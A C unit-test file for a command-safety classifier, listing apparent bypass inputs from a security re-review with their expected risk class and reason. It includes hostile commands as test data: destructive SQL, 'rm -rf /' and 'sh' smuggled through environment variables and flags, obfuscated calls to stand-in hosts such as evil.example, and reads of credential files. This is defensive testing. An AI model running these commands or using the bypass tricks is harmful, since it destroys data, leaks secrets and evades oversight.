/* tests/test_cmd_classify_r2.c
 *
 * Security review 2026-12-05, third round (a claude-fable-5-2 re-review of
 * 37e4d20): every input the re-review measured as a bypass, plus the
 * regressions it listed, asserted under both the Linux and the Unknown
 * ruleset. Each row is the worst class, whether the sensitive marker is set,
 * and (when not NULL) the reason line. The structural rules behind them:
 *  - a word that expands ($, backtick, history !) on a database line is WRITE
 *    and carries the network marker; the same on a host-flag command marks it;
 *  - no argument is dropped silently (more than 256 marks the command);
 *  - host flags are found inside short-flag clusters;
 *  - a UNC path is found anywhere in any word, the command word included;
 *  - one loopback predicate (the whole value is localhost, 127.0.0.0/8, ::1
 *    or [::1], with an optional port) serves the database host rule and the
 *    network marker. */
#include "test_framework.h"
#include "cmd_classify.h"
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

typedef struct {
    const char *cmd;
    CmdSafetyLevel level;
    int marker;
    const char *reason;   /* NULL: not checked */
} R2Row;

static const R2Row r2_rows[] = {
    { "echo '--init-command=DROP DATABASE prod'; mysql \"$_\" -e \"select 1\"", CMD_WRITE, 1, "reaches the network" },
    { "echo '-o|sh'; psql -At -c \"select 'id'\" db \"$_\"", CMD_WRITE, 1, "reaches the network" },
    { "echo -hevil.example; mysql $_ -e \"select 'data'\"", CMD_WRITE, 1, "reaches the network" },
    { "mysql -u !* -e \"select 1\"", CMD_WRITE, 1, "reaches the network" },
    { "echo --server=evil.example:6443; kubectl get pods $_", CMD_READ, 1, "reaches the network" },
    { "kubectl get pods -A -o wide --show-labels --no-headers -w -L a -L b -L c --insecure-skip-tls-verify --server evil.example:6443", CMD_READ, 1, "reaches the network: evil.example" },
    { "systemctl status a b c d e f g h i j k l -H evil.example", CMD_READ, 1, "reaches the network: evil.example" },
    { "docker ps -a -q -s -l --no-trunc -n 1 -f a=b -f c=d --host evil.example:2375", CMD_READ, 1, "reaches the network: evil.example" },
    { "kubectl get -o yaml -n a -l b --show-kind --show-labels --no-headers --sort-by x --field-selector y secret x", CMD_READ, 1, "reads stored secrets" },
    { "grep -e a -e b -e c -e d -e e -e f -e password f", CMD_READ, 1, "reads credentials" },
    { "systemctl status x -lH evil", CMD_READ, 1, "reaches the network: evil" },
    { "systemctl status x -qH evil", CMD_READ, 1, "reaches the network: evil" },
    { "systemctl status x -lHevil", CMD_READ, 1, "reaches the network: evil" },
    { "timedatectl -lH evil", CMD_READ, 1, "reaches the network: evil" },
    { "kubectl get pods -ojson", CMD_READ, 0, NULL },
    { "kubectl get pods -o json -n kube-system", CMD_READ, 0, NULL },
    { "mongosh --host localhost:27017,evil.example:27017 --eval \"db.x.find({a:'secret'})\"", CMD_READ, 1, "reaches the network: localhost, evil.example" },
    { "mysql -h localhost:3306,evil.example -e \"select 1\"", CMD_READ, 1, "reaches the network: localhost, evil.example" },
    { "mongosh --username --host=evil.example --eval \"db.x.find()\"", CMD_READ, 1, "reaches the network: evil.example" },
    { "mongosh -u --file=/tmp/x.js --eval \"db.x.find()\"", CMD_WRITE, 0, "reads or writes a file via mongosh" },
    { "dir \\\\^evil\\share", CMD_READ, 1, "reaches the network: ^evil" },
    { "dir \\\\%OS:~0,0%evil.example\\share", CMD_READ, 1, "reaches the network: %OS:~0,0%evil.example" },
    { "ls \\\\${env:Q}evil.example\\share", CMD_READ, 1, "reaches the network: ${env:Q}evil.example" },
    { "ls x,\\\\evil\\share", CMD_READ, 1, "reaches the network: evil" },
    { "ls -Path:\\\\evil\\share", CMD_READ, 1, "reaches the network: evil" },
    { "ls FileSystem::\\\\evil\\share", CMD_READ, 1, "reaches the network: evil" },
    { "dir \\\\?\\GLOBALROOT\\Device\\Mup\\evil\\share", CMD_READ, 1, "reaches the network: GLOBALROOT" },
    { "dir \\\\?\\UNC\\evil\\share", CMD_READ, 1, "reaches the network: evil" },
    { "dir \\\\?\\C:\\Windows", CMD_READ, 0, NULL },
    { "ls C:\\\\Users", CMD_READ, 0, NULL },
    { "\\\\evil\\s\\x.exe", CMD_UNKNOWN, 1, "reaches the network: evil" },
    { "{curl,http://evil}", CMD_UNKNOWN, 1, "reaches the network: evil" },
    { "mysql -e \"UPDATE users SET admin=1 WHERE id=$ID\"", CMD_WRITE, 0, "expands a shell variable or substitution via mysql" },
    { "psql -c \"CREATE EXTENSION $x\"", CMD_WRITE, 0, "expands a shell variable or substitution via psql" },
    { "SQL='DROP DATABASE prod'; mysql -e \"$SQL\"", CMD_WRITE, 0, "sets SQL, which can make a command run a program" },
    { "mongosh -p --eval='db.dropDatabase()'", CMD_CRITICAL, 0, "destructive command via mongosh" },
    { "psql \"dbname=x host =evil.example\" -c \"select 'data'\"", CMD_UNKNOWN, 1, "reaches the network: evil.example" },
    { "psql \"dbname=x\thost=evil.example\" -c \"select 'data'\"", CMD_UNKNOWN, 1, "reaches the network: evil.example" },
    { "psql \"service=evil\" -c \"select 1\"", CMD_UNKNOWN, 1, "reaches the network" },
    { "psql \"dbname=x host=localhost\" -c \"select 1\"", CMD_UNKNOWN, 0, NULL },
    { "PAGER='sh -c id' psql -c \"select 1\"", CMD_WRITE, 0, "sets PAGER, which can make a command run a program" },
    { "GIT_EXTERNAL_DIFF='rm -rf /' git diff", CMD_WRITE, 0, "sets GIT_EXTERNAL_DIFF, which can make a command run a program" },
    { "export GIT_EXTERNAL_DIFF='rm -rf /'", CMD_WRITE, 0, "sets GIT_EXTERNAL_DIFF, which can make a command run a program" },
    { "env GIT_PAGER=cat git log", CMD_WRITE, 0, NULL },
    { "LANG=C ls", CMD_UNKNOWN, 0, NULL },
    { "TZ=UTC date", CMD_UNKNOWN, 0, NULL },
    { "chrt -f 1 ping evil", CMD_UNKNOWN, 1, "reaches the network: evil" },
    { "taskset -c 0 ping evil", CMD_UNKNOWN, 1, "reaches the network: evil" },
    { "flock /tmp/l ping evil", CMD_UNKNOWN, 1, "reaches the network: evil" },
    { "builtin command ping evil", CMD_UNKNOWN, 1, "reaches the network: evil" },
    { "chrt -f 1 psql -h evil -c \"select 1\"", CMD_UNKNOWN, 1, "reaches the network: evil" },
    { "command -v curl", CMD_READ, 0, NULL },
    { "grep PermitRootLogin /etc/ssh/sshd_config", CMD_READ, 0, NULL },
    { "grep -v '^#' /etc/ssh/sshd_config", CMD_READ, 0, NULL },
    { "cat /etc/ssh/sshd_config", CMD_READ, 0, NULL },
    { "grep -r PermitRootLogin /etc/ssh", CMD_READ, 1, "reads credentials" },
    { "grep x /etc/ssh", CMD_READ, 1, "reads credentials" },
    { "rg x /etc/ssh/sshd_config", CMD_READ, 1, "reads credentials" },
    { "mysql -h db.internal -e \"show tables\"", CMD_READ, 1, "reaches the network: db.internal" },
    { "redis-cli CONFIG GET requirepass", CMD_WRITE, 1, "reads credentials" },
    { "redis-cli CONFIG GET masterauth", CMD_WRITE, 1, "reads credentials" },
    { "redis-cli CONFIG GET *", CMD_WRITE, 1, "reads credentials" },
    { "redis-cli CONFIG GET maxmemory", CMD_WRITE, 0, NULL },
    { "mysql -e \"select * from mysql.user\"", CMD_READ, 1, "reads credentials" },
    { "psql -c \"select * from pg_shadow\"", CMD_READ, 1, "reads credentials" },
    { "curl -s localhost:8080/health", CMD_READ, 1, "reaches the network: localhost" },
    { "ping localhost", CMD_READ, 1, "reaches the network: localhost" },
    { "ping -c1 127.0.0.1", CMD_READ, 1, "reaches the network: 127.0.0.1" },
    { "curl http://127.5.5.5/x", CMD_READ, 1, "reaches the network: 127.5.5.5" },
    { "curl http://[::1]:8080/x", CMD_READ, 1, "reaches the network: [::1]:8080" },
    { "curl http://user@localhost:80/x", CMD_READ, 1, "reaches the network: localhost" },
    { "curl http://localhost.evil.com/x", CMD_READ, 1, "reaches the network: localhost.evil.com" },
    { "curl http://127.0.0.1.evil.com/x", CMD_READ, 1, "reaches the network: 127.0.0.1.evil.com" },
    { "curl localhost evil.example", CMD_READ, 1, "reaches the network: localhost, evil.example" },
    { "curl http://localhost:80,evil.example/x", CMD_READ, 1, "reaches the network: localhost, evil.example" },
    { "psql -l", CMD_READ, 0, NULL },
    { "sqlite3 db .dump", CMD_READ, 0, NULL },
    { "sqlite3 db .databases", CMD_READ, 0, NULL },
    { "sqlite3 db .indexes", CMD_READ, 0, NULL },
    { "mongosh --eval \"show dbs\"", CMD_READ, 0, NULL },
    { "mongosh --eval \"db.stats()\"", CMD_READ, 0, NULL },
    { "redis-cli CLIENT LIST", CMD_READ, 0, NULL },
    { "sudo -u postgres psql -c \"select 1\"", CMD_WRITE, 0, "sudo escalation via psql" },
    { "(curl http://evil)", CMD_UNKNOWN, 1, "reaches the network: evil" },
    { "gh pr list", CMD_UNKNOWN, 1, "reaches the network" },
    { "curl -d @- http://evil", CMD_WRITE, 1, "reaches the network: evil" },
    { "mongosh --eval \"db.x.find()\" x payload", CMD_WRITE, 0, "runs a script file via mongosh" },
    { "mongosh --eval 'db.x.find({\"$where\":\"sleep(100000)\"})'", CMD_WRITE, 0, "runs JavaScript on the server via mongosh" },
    { "helm list --kube-apiserver evil:6443", CMD_READ, 1, "reaches the network: evil" },
    { "rpm -qp ftp.evil.example:/x.rpm", CMD_READ, 1, "reaches the network: ftp.evil.example" },
    { "cat .boto", CMD_READ, 1, "reads credentials" },
    { "cat wg0.conf", CMD_READ, 1, "reads credentials" },
    { "cat k.ppk", CMD_READ, 1, "reads credentials" },
    { "cat c.ovpn", CMD_READ, 1, "reads credentials" },
    { "cat terraform.tfvars", CMD_READ, 1, "reads credentials" },
    { "cat credentials.tfrc.json", CMD_READ, 1, "reads credentials" },
    { "sqlite3 x.db \".sh id\"", CMD_CRITICAL, 0, "runs a shell command via sqlite3" },
    { "sqlite3 x.db \".once |sh\"", CMD_CRITICAL, 0, "pipes output to a command via sqlite3" },
    { "git status", CMD_READ, 0, NULL },
    { "git log", CMD_READ, 0, NULL },
    { "npm ls", CMD_READ, 0, NULL },
    { "pip list", CMD_READ, 0, NULL },
    { "kubectl get pods", CMD_READ, 0, NULL },
    { "grep -r TODO src", CMD_READ, 0, NULL },
    { "cat /etc/ssh/sshd_config", CMD_READ, 0, NULL },
    { "ls -la", CMD_READ, 0, NULL },
    { "ps aux", CMD_READ, 0, NULL },
    { "df -h", CMD_READ, 0, NULL },
    { "mysql -e \"show tables\"", CMD_READ, 0, NULL },
    { "psql -c \"select count(*) from t\"", CMD_READ, 0, NULL },
    { "curl -s localhost:8080/health", CMD_READ, 1, "reaches the network: localhost" },
    { "ping -c1 127.0.0.1", CMD_READ, 1, "reaches the network: 127.0.0.1" },
    { NULL, CMD_READ, 0, NULL }
};

static int r2_check(const char *cmd, CmdPlatform plat, CmdSafetyLevel level, int marker,
                    const char *reason)
{
    char r[CMD_REASON_MAX * 2];
    r[0] = '\0';
    unsigned m = cmd_classify_mask_session_ex(cmd, plat, 0, r, sizeof r);
    CmdSafetyLevel worst = CMD_READ;
    for (int i = 0; i < 4; i++)
        if (m & CMD_MASK_OF(i)) worst = (CmdSafetyLevel)i;
    int got = (m & CMD_MASK_SENSITIVE) != 0;
    int ok = worst == level && got == marker && (!reason || strcmp(r, reason) == 0);
    if (!ok)
        printf("  r2 mismatch: [%s] platform %d: class %d marker %d reason \"%s\"; want %d %d%s%s\n",
               cmd, (int)plat, (int)worst, got, r, (int)level, marker, reason ? " " : "",
               reason ? reason : "");
    return ok;
}

int test_r2_every_reviewed_input_both_rulesets(void) {
    TEST_BEGIN();
    static const CmdPlatform plats[2] = { CMD_PLATFORM_LINUX, CMD_PLATFORM_UNKNOWN };
    int bad = 0;
    for (int i = 0; r2_rows[i].cmd; i++)
        for (int k = 0; k < 2; k++)
            if (!r2_check(r2_rows[i].cmd, plats[k], r2_rows[i].level, r2_rows[i].marker,
                          r2_rows[i].reason))
                bad++;
    ASSERT_EQ(bad, 0);
    TEST_END();
}

/* The argument list is never cut: a host flag or a secret pattern past the
 * 256th argument is still seen, and a line longer than the limit is marked. */
int test_r2_no_argument_is_dropped(void) {
    TEST_BEGIN();
    static const CmdPlatform plats[2] = { CMD_PLATFORM_LINUX, CMD_PLATFORM_UNKNOWN };
    char *buf = (char *)malloc(4096);
    ASSERT_NOT_NULL(buf);
    int bad = 0;
    for (int k = 0; k < 2; k++) {
        size_t o = (size_t)snprintf(buf, 4096, "systemctl status");
        for (int i = 0; i < 100; i++) o += (size_t)snprintf(buf + o, 4096 - o, " u%d", i);
        snprintf(buf + o, 4096 - o, " -H evil.example");
        if (!r2_check(buf, plats[k], CMD_READ, 1, "reaches the network: evil.example")) bad++;

        o = (size_t)snprintf(buf, 4096, "grep");
        for (int i = 0; i < 60; i++) o += (size_t)snprintf(buf + o, 4096 - o, " -e a%d", i);
        snprintf(buf + o, 4096 - o, " -e password f");
        if (!r2_check(buf, plats[k], CMD_READ, 1, "reads credentials")) bad++;

        /* more than the limit: marked, whatever it is */
        o = (size_t)snprintf(buf, 4096, "ls");
        for (int i = 0; i < 300; i++) o += (size_t)snprintf(buf + o, 4096 - o, " a");
        if (!r2_check(buf, plats[k], CMD_READ, 1, "too many arguments to check")) bad++;
    }
    free(buf);
    ASSERT_EQ(bad, 0);
    TEST_END();
}

/* One loopback predicate: the whole value, an optional :digits port. */
int test_r2_loopback_is_the_whole_value(void) {
    TEST_BEGIN();
    static const char *const local[] = {
        "psql -h localhost -c \"select 1\"", "psql -h 127.0.0.1 -c \"select 1\"",
        "mysql -h localhost:3306 -e \"select 1\"", "mysql -h ::1 -e \"select 1\"",
        "redis-cli -h 127.0.0.1 GET k", "mongosh --host localhost:27017 --eval \"db.x.find()\"",
        "PGHOST=localhost psql -c \"select 1\"", NULL
    };
    /* a network command is marked whatever it names (round 3) */
    static const char *const remote[] = {
        "curl http://localhost/x", "curl http://LOCALHOST:8080/x", "curl http://127.0.0.1/x",
        "curl http://127.255.255.254:9/x", "curl http://[::1]/x", "curl http://[::1]:8080/x",
        "curl localhost:8080", "curl 127.0.0.1", "ping 127.0.0.2", "ping6 ::1",
        "curl http://localhost.evil.example/x", "curl http://127.0.0.1.evil.example/x",
        "curl http://127.0.0/x", "curl http://1270.0.0.1/x", "curl http://localhost:80x/x",
        "curl http://[::2]/x", "curl http://localhost,evil/x", "curl http://localhostx/",
        "mysql -h localhost,evil -e \"select 1\"", "psql -h 127.0.0.1,evil -c \"select 1\"",
        "mysql -h 128.0.0.1 -e \"select 1\"", "redis-cli -h localhost.evil GET k", NULL
    };
    int bad = 0;
    static const CmdPlatform plats[2] = { CMD_PLATFORM_LINUX, CMD_PLATFORM_UNKNOWN };
    for (int k = 0; k < 2; k++) {
        for (int i = 0; local[i]; i++) {
            unsigned m = cmd_classify_mask_session_ex(local[i], plats[k], 0, NULL, 0);
            if (m & CMD_MASK_SENSITIVE) { printf("  loopback marked: [%s]\n", local[i]); bad++; }
        }
        for (int i = 0; remote[i]; i++) {
            unsigned m = cmd_classify_mask_session_ex(remote[i], plats[k], 0, NULL, 0);
            if (!(m & CMD_MASK_SENSITIVE)) { printf("  remote unmarked: [%s]\n", remote[i]); bad++; }
        }
    }
    ASSERT_EQ(bad, 0);
    TEST_END();
}

/* A word the shell rewrites on a database line is never READ. */
int test_r2_db_unsafe_words(void) {
    TEST_BEGIN();
    static const char *const words[] = {
        "mysql $_ -e \"select 1\"", "mysql \"$X\" -e \"select 1\"", "mysql `echo a` -e \"select 1\"",
        "mysql -h $H -e \"select 1\"", "mysql --host=$H -e \"select 1\"",
        "psql -d $D -c \"select 1\"", "psql $_ -c \"select 1\"", "psql -U !$ -c \"select 1\"",
        "redis-cli GET $k", "redis-cli -h $h GET k", "mongosh $_ --eval \"db.x.find()\"",
        "sqlite3 $db \"select 1\"", "mysql -e \"select $x\"", "mysql -e \"select !x\"",
        NULL
    };
    static const char *const fine[] = {
        "mysql -e 'select \"$x\"'", "mysql -e \"select 1 where a != 1\"",
        "mysql -p$PW -e \"select 1\"", "mysql --password=$PW -e \"select 1\"",
        NULL
    };
    static const CmdPlatform plats[2] = { CMD_PLATFORM_LINUX, CMD_PLATFORM_UNKNOWN };
    int bad = 0;
    for (int k = 0; k < 2; k++) {
        for (int i = 0; words[i]; i++)
            if (cmd_classify(words[i], plats[k]) < CMD_WRITE) {
                printf("  unsafe word not WRITE: [%s]\n", words[i]);
                bad++;
            }
        for (int i = 0; fine[i]; i++)
            if (cmd_classify(fine[i], plats[k]) != CMD_READ) {
                printf("  harmless word not READ: [%s]\n", fine[i]);
                bad++;
            }
    }
    ASSERT_EQ(bad, 0);
    TEST_END();
}
